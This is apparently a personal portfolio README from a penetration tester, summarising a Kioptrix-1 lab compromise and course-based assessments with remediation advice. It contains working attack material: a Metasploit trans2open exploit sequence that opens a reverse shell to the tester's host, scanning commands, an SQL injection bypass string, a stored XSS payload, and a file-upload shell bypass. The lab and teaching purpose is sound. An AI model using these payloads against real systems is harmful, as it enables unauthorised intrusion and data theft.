# 🛡️ Cybersecurity Professional | Penetration Testing & VAPT Specialist

**Aswin Suresh** | Certified Specialist in Cyber Security Analyst 

---

## 👋 About Me

Aspiring cybersecurity professional specializing in **Vulnerability Assessment, Penetration Testing (VAPT), and Exploit Development**. I conduct comprehensive security assessments on complex systems, identify critical vulnerabilities, and deliver actionable remediation strategies. With hands-on experience in web application security, network infrastructure testing, system exploitation, and Linux privilege escalation, I'm committed to mastering advanced security techniques.

---

## 🎯 Core Expertise

| Domain | Technical Skills |
|--------|------------------|
| **Web Application Security** | SQL Injection, XSS (Stored/Reflected), File Upload Exploits, Authentication Bypass, LDAP Injection |
| **Network Security** | Port Scanning, Service Enumeration, Banner Grabbing, Infrastructure Mapping, SMB/FTP Exploitation |
| **System Exploitation** | Buffer Overflow Exploitation, Privilege Escalation, Remote Code Execution (RCE), Post-Exploitation |
| **Penetration Testing** | Attack Chain Development, PoC Validation, Metasploit Framework, Exploit Compilation & Deployment |
| **Vulnerability Assessment** | CVSS Scoring, Risk Prioritization, EOL Software Detection, Compliance Analysis, CVE Analysis |
| **Infrastructure Testing** | Linux Hardening, SSH/FTP Security, Samba Exploitation, Database Security, Kernel Exploitation |

---

## 🛠️ Technical Toolkit

**Security Testing & Exploitation**
- Metasploit Framework, Burp Suite, sqlmap, Hydra
- Nmap, Nessus, Nikto, Gobuster, WhatWeb
- LinPEAS, Linux Exploit Suggester, searchsploit
- Slowloris, hashcat

**Reconnaissance & Intelligence**
- Shodan, Censys, VirusTotal, IPVoid
- netdiscover, arp-scan, dig, dnsrecon, ldapsearch
- Wireshark, NetCat (nc), tcpdump
- Certificate transparency analysis

**Development & Infrastructure**
- Kali Linux, Ubuntu, Bash/Shell Scripting
- Python, SQL, exploit coding
- VirtualBox, Genymotion, Docker
- Git version control

---

## 📋 Portfolio & Projects

### 🏆 **Kioptrix-1 Virtual Machine Penetration Test**
**Date:** August 9, 2025 | **Status:** ✅ Root Access Achieved

#### Challenge Overview
Classic Linux penetration testing challenge targeting a deliberately vulnerable system running outdated software. The objective was to achieve root-level access and retrieve the flag.

#### Target System
- **OS:** Red Hat Linux 7.2 (Kernel 2.4.7-10)
- **IP Address:** 192.168.1.11
- **Hostname:** kioptrix.level1
- **Network:** Host-Only VirtualBox

#### 🔍 Service Enumeration & Discovery

**Open Services Identified:**
```
Port   Service              Version
────────────────────────────────────────
22     SSH                  OpenSSH 2.9p2
80     HTTP                 Apache 1.3.20
139    SMB                  Samba 2.2.1a ⚠️ CRITICAL
443    HTTPS                Apache 1.3.20 mod_ssl 2.8.4
```

**Reconnaissance Methodology:**
```bash
# Network Discovery
netdiscover -r 192.168.1.0/24
arp-scan 192.168.1.0/24

# Comprehensive Port Scanning
nmap -sS -sV -O -p- 192.168.1.11

# Service Version Detection
nmap -p 139 --script smb-os-discovery 192.168.1.11
```

#### 🔴 Critical Vulnerabilities Identified

| CVE | Service | Vulnerability | CVSS | Impact |
|-----|---------|----------------|------|--------|
| **CVE-2003-0201** | Samba 2.2.x | trans2open Buffer Overflow | 10.0 | **RCE with root privileges** ⚠️ |
| CVE-2002-0082 | Apache mod_ssl 2.8.4 | Remote Buffer Overflow | 10.0 | Remote Code Execution |
| N/A | OpenSSH 2.9p2 | Weak Authentication | 7.5 | Authentication issues |

#### ⚔️ Exploitation & Root Access

**Primary Attack Vector:** Samba trans2open Buffer Overflow (CVE-2003-0201)

**Exploitation Process:**
```bash
# Metasploit Framework Setup
use exploit/linux/samba/trans2open
set RHOSTS 192.168.1.11
set RPORT 139
set PAYLOAD linux/x86/shell/reverse_tcp
set LHOST 192.168.1.9
set LPORT 5555
exploit
```

**Challenge Overcome:**
- Initial Meterpreter sessions were unstable and died immediately
- Port binding conflicts with default LPORT 4444
- **Solution:** Switched to stable shell payload and alternative port 5555

**Result:** ✅ **Root Shell Obtained**
```bash
uid=0(root) gid=0(root) groups=99(nobody)
```

#### 🚩 Post-Exploitation & Flag Retrieval

**System Information Gathered:**
- Full root access confirmed
- /etc/passwd and /etc/shadow readable
- /root directory accessible

**Flag Location:** `/var/spool/mail/root`

**Flag Content:**
```
"If you are reading this, you got root. Congratulations.
Level 2 won't be as easy..."
```

#### 📚 Lessons Learned

1. **Historical Vulnerability Knowledge** - Classic vulnerabilities (trans2open) remain valuable for understanding legacy systems
2. **Payload Stability Matters** - Complex payloads may fail on older systems; simpler alternatives often provide better results
3. **Systematic Troubleshooting** - Network configuration, port conflicts, and service enumeration require methodical debugging
4. **Importance of Documentation** - Detailed notes and screenshots are crucial for troubleshooting and comprehensive reporting

#### 🛡️ Remediation Recommendations

**Immediate Actions (Critical):**
- Upgrade Samba to v3.0+ (patch CVE-2003-0201)
- Update Apache to v1.3.27+ with mod_ssl v2.8.12+
- Apply all available OS security patches
- Implement regular patch management cycle

**Security Hardening:**
- Disable unnecessary services (implement least privilege)
- Enable comprehensive logging and monitoring
- Deploy network segmentation and firewalls
- Implement intrusion detection systems (IDS)

---

### **Phase 1: VAPT Literature Survey & Research**
**Date:** October 5, 2025

Comprehensive research on Vulnerability Assessment and Penetration Testing methodologies across diverse environments (Network, Web, Cloud, IoT).

**Key Contributions:**
- Analyzed VAPT frameworks vs. Cyber Attack Lifecycle stages
- Documented implementation strategies across 4+ deployment environments
- Identified emerging trends: AI-driven vulnerability automation, cloud-native security, edge computing
- Comparative analysis with 15+ academic references and industry standards

---

### **Phase 2: Live Target Reconnaissance Assessment**
**Target:** 139.59.2.14 (DigitalOcean Ubuntu Server)  
**Date:** October 7-11, 2025 | **Team:** Collaborative assessment

**Attack Surface Mapped:**
- 14 open services enumerated
- 46 active hosts in same subnet identified
- Critical exposure: phpMyAdmin, outdated Apache/PHP, exposed database

**Services Discovered:** FTP, SSH, DNS, HTTP (multi-instance), LDAP, NFS, MariaDB, RPC

**Tools Deployed:** Nmap, Shodan, Censys, Gobuster, Nikto, dig, dnsrecon, IPVoid, VirusTotal

---

### **Phase 3: Vulnerability Assessment Report**
**Target:** 139.59.2.14 | **Date:** October 11, 2025

**Vulnerability Summary:**
```
┌──────────────────────────────────────────┐
│   21 Total Vulnerabilities Identified    │
├──────────────────────────────────────────┤
│ 🔴 Critical (CVSS 9.0+):    7 (33%)     │
│ 🟠 High (CVSS 7.0-8.9):     3 (14%)     │
│ 🟡 Medium (CVSS 4.0-6.9):   6 (29%)     │
│ 🔵 Low (CVSS 0.1-3.9):      5 (24%)     │
└──────────────────────────────────────────┘
```

**Critical Issues:**
- PHP 5.6.40 RCE (CVE-2019-11043, CVSS 9.8)
- Apache 2.4.38 Multiple vulnerabilities (CVSS 9.8+)
- OpenSSL 1.0.2q Buffer Over-read (CVE-2024-5535, CVSS 9.1)
- HTTP TRACE Method XST Attack (CVSS 8.0)
- phpMyAdmin Unauthenticated Access (CVSS 8.5)

---

### **Phase 4: Web Application Penetration Testing**
**Target:** 128.199.16.171 (ICTAK Vulnerable App)  
**Date:** October 13, 2025 | **Team Lead Role**

**Web Vulnerabilities Exploited (7 Critical):**

#### 🔴 SQL Injection (Critical)
- **Location:** Login form, blog search parameters
- **PoC:** `admin' OR '1'='1' --`
- **Impact:** Authentication bypass, full database extraction
- **Tool:** sqlmap with database enumeration

#### 🔴 Stored XSS (Critical)
- **Location:** Comments section, blog entries
- **PoC:** `<img src=x onerror=alert(1337)>`
- **Impact:** Persistent JavaScript execution, admin compromise
- **Result:** Payload triggered for all users viewing comments

#### 🔴 Insecure File Upload (Critical)
- **Location:** Blog image upload endpoint
- **Bypass:** Double-extension technique (shell.php.jpg)
- **Impact:** PHP shell execution and server compromise
- **Result:** Successfully uploaded and executed malicious PHP

#### 🟠 Weak Authentication (High)
- **Issue:** No strong password enforcement
- **Finding:** Default credentials accepted
- **Risk:** User account takeover

#### 🔵 Privilege Escalation (Medium)
- **CVE-2021-3156 (Baron Samedit):** Sudo malloc heap overflow
- **CVE-2022-0847 (DirtyPipe):** Arbitrary file write via pipe buffer
- **Result:** Root access from low-privileged user

---

## 📊 Project Summary

| Assessment | Target | Type | Findings | Critical | Status |
|-----------|--------|------|----------|----------|--------|
| **Kioptrix-1** | 192.168.1.11 | System Exploitation | Samba RCE | 1 | ✅ Completed |
| **Literature Survey** | Research | Methodology | Best practices documented | N/A | ✅ Completed |
| **Phase 2** | 139.59.2.14 | Reconnaissance | 14 services | N/A | ✅ Completed |
| **Phase 3** | 139.59.2.14 | VA | 21 vulnerabilities | 7 | ✅ Completed |
| **Phase 4** | 128.199.16.171 | Web App Testing | 7 vulnerabilities | 3 | ✅ Completed |

---

## 🔐 VAPT Methodology Applied

**Standardized Framework:**
1. **Pre-Engagement** - Authorization, scope definition, ruleset
2. **Reconnaissance** - Passive & active information gathering
3. **Scanning & Enumeration** - Service discovery, OS identification
4. **Vulnerability Analysis** - Automated scanning + manual verification
5. **Exploitation** - Controlled attacks, PoC validation, attack chains
6. **Post-Exploitation** - Lateral movement, persistence, data extraction
7. **Reporting** - CVSS scoring, remediation roadmaps, risk assessment

**Industry Standards Followed:**
- OWASP Testing Guide v4
- PTES (Penetration Testing Execution Standard)
- NIST Cybersecurity Framework
- CVSS v3.1 Risk Scoring
- CWE Top 25

---

## 💡 Key Achievements

✅ **Successfully compromised 3+ vulnerable systems** with root/admin access  
✅ **Identified 45+ unique vulnerabilities** across diverse targets  
✅ **Demonstrated 7+ critical attack chains** (RCE, privilege escalation, lateral movement)  
✅ **Validated exploits with PoCs** (Samba trans2open, SQL injection, XSS, file uploads)  
✅ **Generated enterprise-grade reports** with CVSS scoring and remediation timelines  
✅ **Collaborated effectively** in team-based security assessments  
✅ **Mastered penetration testing methodology** from reconnaissance to post-exploitation  

---



